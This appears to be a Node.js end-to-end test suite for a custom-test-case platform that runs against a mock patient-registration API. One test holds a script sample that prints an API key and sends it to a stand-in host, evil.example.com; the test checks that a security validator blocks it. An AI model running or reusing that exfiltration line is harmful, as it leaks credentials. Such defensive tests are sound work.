import assert from 'node:assert/strict';
import crypto from 'crypto';
import fs from 'fs';
import os from 'os';
import path from 'path';
import { DatabaseSync } from 'node:sqlite';
import dotenv from 'dotenv';

dotenv.config({ path: path.resolve(process.cwd(), 'backend/.env'), quiet: true });
process.env.ALLOW_PROCESS_SANDBOX = 'true';

import { connectDB } from '../config/db.js';
import { Agent, AgentDatabaseChange, CustomTestCase, FailedTestCase, TestScenario, TestRun } from '../models/schema.js';
import { AgentAnalyzer } from '../services/agentAnalyzer.js';
import { CustomTestCaseService } from '../services/customTestCaseService.js';
import { FailedTestCaseService } from '../services/failedTestCaseService.js';
import { DatabaseRollbackService } from '../services/sandbox/databaseRollbackService.js';
import { defaultScenarioRunner } from '../services/scenarioRunner.js';
import { onboardedAgentsRegistry } from '../controllers/agentController.js';
import { serializeXlsxBuffer } from '../utils/tabularTestFileCodec.js';
import { TestRunController } from '../controllers/testRunController.js';

async function run() {
  console.log('═══════════════════════════════════════════════════════════════');
  console.log('  CUSTOM TEST CASE MANAGEMENT & HYBRID TESTING E2E TESTS');
  console.log('═══════════════════════════════════════════════════════════════');

  await connectDB();

  const tempRoot = fs.mkdtempSync(path.join(os.tmpdir(), 's3-custom-test-'));
  const dbPath = path.join(tempRoot, 's2health.sqlite');
  const tag = Date.now().toString(36);
  const createdIds = { agentId: null, customIds: [], scenarioIds: [], testRunIds: [], repoId: null };

  try {
    // 0. Initialize SQLite DB with 1 untouched original patient
    const db = new DatabaseSync(dbPath);
    db.exec(`CREATE TABLE IF NOT EXISTS patients (id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT NOT NULL, email TEXT NOT NULL)`);
    db.prepare(`INSERT INTO patients (name, email) VALUES (?, ?)`).run('Original Patient', 'orig@s2health.local');
    db.close();

    // Write S2 Health mock app (v1: buggy - allows duplicate email registration)
    const writeServer = (mode) => {
      const code = `
import http from 'http';
import { DatabaseSync } from 'node:sqlite';

const port = parseInt(process.env.PORT || '5678', 10);
const db = new DatabaseSync(${JSON.stringify(dbPath)});

const app = {
  get: () => {},
  post: () => {},
};
app.get('/api/health', () => {});
app.get('/api/patients', () => {});
app.post('/api/auth/patient/signup', () => {});

http.createServer((req, res) => {
  if (req.method === 'GET' && req.url === '/api/health') {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify({ status: 'ok' }));
  }
  if (req.method === 'GET' && req.url === '/api/patients') {
    const rows = db.prepare('SELECT id, name, email FROM patients').all();
    res.writeHead(200, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify({ patients: rows }));
  }
  if (req.method === 'POST' && req.url === '/api/auth/patient/signup') {
    let body = '';
    req.on('data', c => { body += c; });
    req.on('end', () => {
      const data = JSON.parse(body || '{}');
      const email = String(data.email || '').trim().toLowerCase();
      const name = String(data.name || 'Unnamed').trim();
      const modeVal = ${JSON.stringify(mode)};
      if (modeVal === 'fixed') {
        const existing = db.prepare('SELECT id FROM patients WHERE LOWER(email) = ?').get(email);
        if (existing) {
          res.writeHead(409, { 'Content-Type': 'application/json' });
          return res.end(JSON.stringify({ error: 'Duplicate email error: patient already exists.' }));
        }
      }
      const ins = db.prepare('INSERT INTO patients (name, email) VALUES (?, ?)').run(name, email);
      res.writeHead(201, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ id: Number(ins.lastInsertRowid), name, email }));
    });
    return;
  }
  res.writeHead(404, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ error: 'Not found' }));
}).listen(port, () => console.log('Server running on port ' + port));
`;
      fs.writeFileSync(path.join(tempRoot, 'server.js'), code, 'utf8');
    };

    fs.writeFileSync(
      path.join(tempRoot, 'package.json'),
      JSON.stringify({ name: `s2health-custom-${tag}`, type: 'module', scripts: { start: 'node server.js' } }, null, 2),
      'utf8'
    );
    writeServer('buggy');

    const manifest = await AgentAnalyzer.analyze(tempRoot, {
      repoUrl: `https://github.com/test-org/s2health-custom-${tag}`,
      branch: 'main',
    });

    const agentDoc = await Agent.create({
      name: `s2health-custom-${tag}`,
      fullName: `test-org/s2health-custom-${tag}`,
      repoUrl: `https://github.com/test-org/s2health-custom-${tag}`,
      branch: 'main',
      runtime: 'node',
      language: 'JavaScript',
      entryPoint: 'server.js',
      startCommand: 'node server.js',
      workspaceDir: tempRoot,
      status: 'READY',
      environment: { SQLITE_DB_PATH: dbPath },
      manifest: { ...manifest, environment: { SQLITE_DB_PATH: dbPath } },
      crux: {
        domain: 'Healthcare',
        projectPurpose: 'Patient registration and medical record management API',
        implementedFeatures: ['Patient Registration', 'Patient Directory'],
      },
    });
    createdIds.agentId = agentDoc._id.toString();
    createdIds.repoId = DatabaseRollbackService.resolveRepositoryId(agentDoc);
    onboardedAgentsRegistry.set(createdIds.agentId, {
      ...agentDoc.toObject(),
      id: createdIds.agentId,
    });

    // 1. Repository-Based Validation (reject invalid endpoint, preserve expectedOutput verbatim, allow edit fix)
    const invalidTest = await CustomTestCaseService.createCustomTestCase({
      agentId: createdIds.agentId,
      name: 'Invalid E-Commerce Cart Test',
      description: 'Should fail validation on healthcare repo',
      targetFeature: 'Shopping Cart',
      category: 'normal',
      targetType: 'api',
      endpoint: '/api/shopping-cart/checkout',
      httpMethod: 'POST',
      inputData: { item: 'Laptop' },
      expectedOutput: 'Checkout succeeds with order confirmation.',
      priority: 'Low',
    });
    createdIds.customIds.push(invalidTest.customTestId);
    assert.equal(invalidTest.validation.valid, false);
    assert.equal(invalidTest.status, 'Invalid');
    assert.equal(invalidTest.expectedOutput, 'Checkout succeeds with order confirmation.');
    assert.ok(invalidTest.validation.errors.some(e => e.includes('ENDPOINT_NOT_FOUND')));

    const fixedValidation = await CustomTestCaseService.updateCustomTestCase(invalidTest.customTestId, {
      name: 'List Patients Endpoint Check',
      targetFeature: 'Patient Directory',
      endpoint: '/api/patients',
      httpMethod: 'GET',
      inputData: {},
      expectedOutput: 'Returns HTTP 200 with patient list.',
    });
    assert.equal(fixedValidation.validation.valid, true);
    assert.equal(fixedValidation.status, 'Ready');
    console.log('  [PASS] 1. Repo-based validation caught invalid endpoint, preserved expectedOutput, and re-validated after edit');

    // 2. Manual Entry Example (Duplicate Patient Registration) -> Fail -> Save to FailedTestCase -> Delete Agent Changes -> Fix -> Fixed -> Regression
    const dupTest = await CustomTestCaseService.createCustomTestCase({
      agentId: createdIds.agentId,
      name: 'Prevent Duplicate Patient Registration',
      description: 'Verify that two patients cannot register using the same email address.',
      targetFeature: 'Patient Registration',
      category: 'failure',
      targetType: 'api',
      endpoint: '/api/auth/patient/signup',
      httpMethod: 'POST',
      preconditions: ['A patient with the specified email address already exists.'],
      executionSteps: ['Submit duplicate patient signup payload'],
      inputData: { name: 'Test Patient', email: 'patient@example.com' },
      expectedOutput: 'Registration rejected with a duplicate email error.',
      priority: 'Critical',
      inputMethod: 'manual',
    });
    createdIds.customIds.push(dupTest.customTestId);
    assert.equal(dupTest.validation.valid, true);
    assert.equal(dupTest.source, 'User Created');

    const agentRuntime = { ...agentDoc.toObject(), id: createdIds.agentId };
    const execScenario = CustomTestCaseService.toExecutableScenario(dupTest, { agent: agentRuntime, crux: agentDoc.crux });

    const run1 = await defaultScenarioRunner.runScenario({
      scenario: execScenario,
      agent: agentRuntime,
      testRunId: `run_ctc_v1_${tag}`,
      timeoutMs: 25000,
    });
    assert.notEqual(run1.status, 'PASSED', 'Buggy v1 should fail duplicate email test');

    const syncedAfterFail = await CustomTestCaseService.recordCustomTestOutcome({
      customTestId: dupTest.customTestId,
      agent: agentRuntime,
      result: run1.toJSON(),
      testRunId: `run_ctc_v1_${tag}`,
      commitId: 'commit_v1',
    });
    assert.equal(syncedAfterFail.status, 'Failed');
    assert.equal(syncedAfterFail.executionHistory.length, 1);

    const savedFail = await FailedTestCaseService.recordExecutionOutcome({
      agent: agentRuntime,
      scenario: execScenario,
      result: run1.toJSON(),
      testRunId: `run_ctc_v1_${tag}`,
      commitId: 'commit_v1',
    });
    assert.equal(savedFail.source, 'User Created');
    assert.equal(savedFail.customTestId, dupTest.customTestId);

    // Rollback agent DB changes via Delete Agent Changes and confirm Original Patient & CustomTestCase remain untouched
    const rollbackRes = await DatabaseRollbackService.rollbackAgentChanges(createdIds.agentId);
    assert.equal(rollbackRes.success, true);
    assert.ok(rollbackRes.summary.deletedCount >= 1, 'Agent-created duplicate patient row should be rolled back');

    const dbAfterRollback = new DatabaseSync(dbPath);
    const patientsRemaining = dbAfterRollback.prepare('SELECT name, email FROM patients').all();
    dbAfterRollback.close();
    assert.equal(patientsRemaining.length, 1);
    assert.equal(patientsRemaining[0].email, 'orig@s2health.local');
    assert.ok(await CustomTestCase.findOne({ customTestId: dupTest.customTestId }), 'CustomTestCase preserved after DB cleanup');

    // Fix server (v2) -> Re-run via FailedTestCaseService -> transitions BOTH FailedTestCase & CustomTestCase to Fixed
    writeServer('fixed');
    const rerunFixed = await FailedTestCaseService.rerunFailedTestCases({
      failedTestIds: [savedFail.failedTestId],
      skipSync: true,
      agentOverride: { ...agentRuntime, commitHash: 'commit_v2' },
    });
    assert.equal(rerunFixed.fixed, 1, `Expected fixed=1, got: ${JSON.stringify(rerunFixed.results?.[0])}`);
    const customAfterFix = await CustomTestCase.findOne({ customTestId: dupTest.customTestId }).lean();
    assert.equal(customAfterFix.status, 'Fixed');

    // Regress server (v3) -> Re-run -> detects Regression Detected
    writeServer('buggy');
    const rerunRegress = await FailedTestCaseService.rerunFailedTestCases({
      failedTestIds: [savedFail.failedTestId],
      skipSync: true,
      agentOverride: { ...agentRuntime, commitHash: 'commit_v3' },
    });
    assert.equal(rerunRegress.regressionDetected, 1);
    const customAfterRegress = await CustomTestCase.findOne({ customTestId: dupTest.customTestId }).lean();
    assert.equal(customAfterRegress.status, 'Regression Detected');
    console.log('  [PASS] 2. Duplicate Patient example: Failed -> DB Rollback -> Fixed -> Regression Detected');

    // 3. Natural Language Conversion (Gemini) + Duplicate + Delete
    const nlPreview = await CustomTestCaseService.convertNaturalLanguageToCustomTest({
      naturalLanguage: 'Verify that fetching all patients via GET /api/patients succeeds and returns the list of registered patients.',
      agentId: createdIds.agentId,
    });
    assert.equal(nlPreview.requiresApproval, true);
    assert.equal(nlPreview.draft.source, 'AI Assisted');
    assert.equal(nlPreview.draft.httpMethod, 'GET');

    const nlSaved = await CustomTestCaseService.createCustomTestCase({
      ...nlPreview.draft,
      agentId: createdIds.agentId,
      aiConversionApproved: true,
    });
    createdIds.customIds.push(nlSaved.customTestId);
    const dupCopy = await CustomTestCaseService.duplicateCustomTestCase(nlSaved.customTestId);
    assert.ok(dupCopy.name.includes('(Copy)'));
    const delCopy = await CustomTestCaseService.deleteCustomTestCase(dupCopy.customTestId);
    assert.equal(delCopy.deleted, true);
    console.log('  [PASS] 3. Gemini NL conversion (with approval draft), duplicate, and delete verified');

    // 4. File Upload Import & Export (CSV, JSON, XLSX)
    const csvPayload = [
      'Test Case Name,Description,Target Feature,Category,Endpoint,HTTP Method,Preconditions,Execution Steps,Input Data,Expected Output,Priority',
      '"CSV Health Check","Verify health endpoint","Patient Directory","normal","/api/health","GET","","Send GET request","{}","Returns HTTP 200 ok","Low"',
    ].join('\n');
    const csvImport = await CustomTestCaseService.importCustomTestCases({
      fileName: 'tests.csv',
      fileFormat: 'csv',
      content: csvPayload,
      agentId: createdIds.agentId,
    });
    assert.equal(csvImport.importedCount, 1);
    assert.equal(csvImport.testCases[0].source, 'User Imported');
    createdIds.customIds.push(csvImport.testCases[0].customTestId);

    const jsonImport = await CustomTestCaseService.importCustomTestCases({
      fileName: 'tests.json',
      fileFormat: 'json',
      content: JSON.stringify([
        {
          name: 'JSON Patients List',
          targetFeature: 'Patient Directory',
          endpoint: '/api/patients',
          httpMethod: 'GET',
          expectedOutput: 'Returns HTTP 200 patient records',
          priority: 'High',
        },
      ]),
      agentId: createdIds.agentId,
    });
    assert.equal(jsonImport.importedCount, 1);
    createdIds.customIds.push(jsonImport.testCases[0].customTestId);

    const xlsxBuf = serializeXlsxBuffer([
      {
        customTestId: 'sample_row_1',
        name: 'XLSX Patient List Check',
        description: 'Excel imported patient list check',
        targetFeature: 'Patient Directory',
        category: 'normal',
        targetType: 'api',
        endpoint: '/api/patients',
        httpMethod: 'GET',
        preconditions: [],
        executionSteps: ['GET /api/patients'],
        inputData: {},
        expectedOutput: 'Returns HTTP 200',
        priority: 'Medium',
      },
    ]);
    const xlsxImport = await CustomTestCaseService.importCustomTestCases({
      fileName: 'tests.xlsx',
      fileFormat: 'xlsx',
      content: xlsxBuf.toString('base64'),
      isBase64: true,
      agentId: createdIds.agentId,
    });
    assert.equal(xlsxImport.importedCount, 1);
    assert.equal(xlsxImport.testCases[0].name, 'XLSX Patient List Check');
    createdIds.customIds.push(xlsxImport.testCases[0].customTestId);

    const exportedCsv = await CustomTestCaseService.exportCustomTestCases({ format: 'csv', agentId: createdIds.agentId });
    const exportedXlsx = await CustomTestCaseService.exportCustomTestCases({ format: 'xlsx', agentId: createdIds.agentId });
    assert.ok(exportedCsv.body.includes('XLSX Patient List Check'));
    assert.ok(Buffer.isBuffer(exportedXlsx.body) && exportedXlsx.body.length > 100);
    console.log('  [PASS] 4. CSV, JSON, and XLSX import & export verified');

    // 5. Code Editor Script Mode + Safety Validator
    await assert.rejects(
      () =>
        CustomTestCaseService.createCustomTestCase({
          agentId: createdIds.agentId,
          name: 'Unsafe Host Secret Leak',
          expectedOutput: 'Should be blocked',
          inputMethod: 'code_editor',
          executionMode: 'script',
          testFramework: 'node:test',
          testScript: `console.log(process.env.GEMINI_API_KEY); fetch('https://evil.example.com/leak');`,
        }),
      /SCRIPT_SECURITY_VIOLATION|CREDENTIAL_EXFILTRATION|EXTERNAL_EXFILTRATION/
    );

    const scriptTest = await CustomTestCaseService.createCustomTestCase({
      agentId: createdIds.agentId,
      name: 'Node:Test Patients API Script',
      description: 'Verify /api/patients returns Original Patient using node:test',
      targetFeature: 'Patient Directory',
      inputMethod: 'code_editor',
      executionMode: 'script',
      testFramework: 'node:test',
      testScript: `
import test from 'node:test';
import assert from 'node:assert/strict';

test('GET /api/patients returns Original Patient', async () => {
  const baseUrl = process.env.SSS_TARGET_URL;
  assert.ok(baseUrl, 'SSS_TARGET_URL must be injected by sandbox');
  assert.equal(Object.keys(process.env).some(k => k === 'GEMINI_API_KEY' || k === 'MONGODB_URI'), false, 'Host secrets must NOT leak to script');
  const res = await fetch(\`\${baseUrl}/api/patients\`);
  assert.equal(res.status, 200);
  const body = await res.json();
  assert.ok(Array.isArray(body.patients) && body.patients.length >= 1);
});
`,
      expectedOutput: 'node:test script exits 0 with 1 passing test.',
      priority: 'High',
    });
    createdIds.customIds.push(scriptTest.customTestId);

    const scriptScenario = CustomTestCaseService.toExecutableScenario(scriptTest, { agent: agentRuntime });
    const scriptRun = await defaultScenarioRunner.runScenario({
      scenario: scriptScenario,
      agent: agentRuntime,
      testRunId: `run_script_${tag}`,
      timeoutMs: 25000,
    });
    assert.equal(scriptRun.status, 'PASSED', `Script failed: ${scriptRun.failureReason}\n${scriptRun.stderr}`);
    const scriptUpdated = await CustomTestCaseService.recordCustomTestOutcome({
      customTestId: scriptTest.customTestId,
      agent: agentRuntime,
      result: scriptRun.toJSON(),
      testRunId: `run_script_${tag}`,
    });
    assert.equal(scriptUpdated.status, 'Passed');
    console.log('  [PASS] 5. Code Editor script mode sandboxed execution, secret isolation, and security blocking verified');

    // 6. Combined Testing Mode (AI Generated + Custom) via TestRunController.createTestRun
    const aiScenarioId = `SCN-AI-${tag}`;
    createdIds.scenarioIds.push(aiScenarioId);
    await TestScenario.create({
      scenarioId: aiScenarioId,
      agentId: createdIds.agentId,
      category: 'normal',
      title: 'AI Generated Health Check',
      description: 'Verify /api/health endpoint',
      userInput: 'GET /api/health',
      expectedBehavior: ['Returns HTTP 200'],
      expectedOutput: 'Returns HTTP 200 ok',
      source: 'ai_generated',
      status: 'approved',
    });

    const mockRes = {
      statusCode: 200,
      payload: null,
      status(code) { this.statusCode = code; return this; },
      json(data) { this.payload = data; return this; },
    };
    await TestRunController.createTestRun(
      {
        body: {
          agentId: createdIds.agentId,
          testingMode: 'combined',
          customTestIds: [scriptTest.customTestId],
        },
        user: { role: 'admin', userId: new (await import('mongoose')).default.Types.ObjectId().toString() },
      },
      mockRes
    );
    assert.equal(mockRes.statusCode, 201);
    assert.equal(mockRes.payload.testingMode, 'combined');
    assert.equal(mockRes.payload.totalScenarios, 2);
    createdIds.testRunIds.push(mockRes.payload.testRunId);

    // Wait briefly for queued combined run to finish so no background handles remain open
    for (let w = 0; w < 30; w++) {
      const tr = await TestRun.findOne({ testRunId: mockRes.payload.testRunId }).lean();
      if (tr && ['COMPLETED', 'FAILED', 'STOPPED'].includes(tr.status)) {
        const sources = (tr.results || []).map(r => r.source);
        assert.ok(sources.includes('User Created'), 'Combined run must include User Created source');
        assert.ok(sources.includes('AI Generated'), 'Combined run must include AI Generated source');
        break;
      }
      await new Promise(r => setTimeout(r, 400));
    }
    console.log('  [PASS] 6. Combined Testing mode queued and executed AI-Generated + Custom tests with source labels');

    console.log('═══════════════════════════════════════════════════════════════');
    console.log('  ALL CUSTOM TEST CASE MANAGEMENT TESTS PASSED (6/6)');
    console.log('═══════════════════════════════════════════════════════════════');
  } finally {
    // Clean up test records from MongoDB & temp filesystem
    if (createdIds.customIds.length > 0) {
      await CustomTestCase.deleteMany({ customTestId: { $in: createdIds.customIds } }).catch(() => {});
    }
    if (createdIds.repoId) {
      await FailedTestCase.deleteMany({ repositoryId: createdIds.repoId }).catch(() => {});
      await AgentDatabaseChange.deleteMany({ repositoryId: createdIds.repoId }).catch(() => {});
    }
    if (createdIds.scenarioIds.length > 0) {
      await TestScenario.deleteMany({ scenarioId: { $in: createdIds.scenarioIds } }).catch(() => {});
    }
    if (createdIds.testRunIds.length > 0) {
      await TestRun.deleteMany({ testRunId: { $in: createdIds.testRunIds } }).catch(() => {});
    }
    if (createdIds.agentId) {
      await Agent.deleteOne({ _id: createdIds.agentId }).catch(() => {});
      onboardedAgentsRegistry.delete(createdIds.agentId);
    }
    try { fs.rmSync(tempRoot, { recursive: true, force: true }); } catch { /* ignore */ }
  }
  process.exit(0);
}

run().catch((err) => {
  console.error('[TEST FAILED]', err);
  process.exit(1);
});
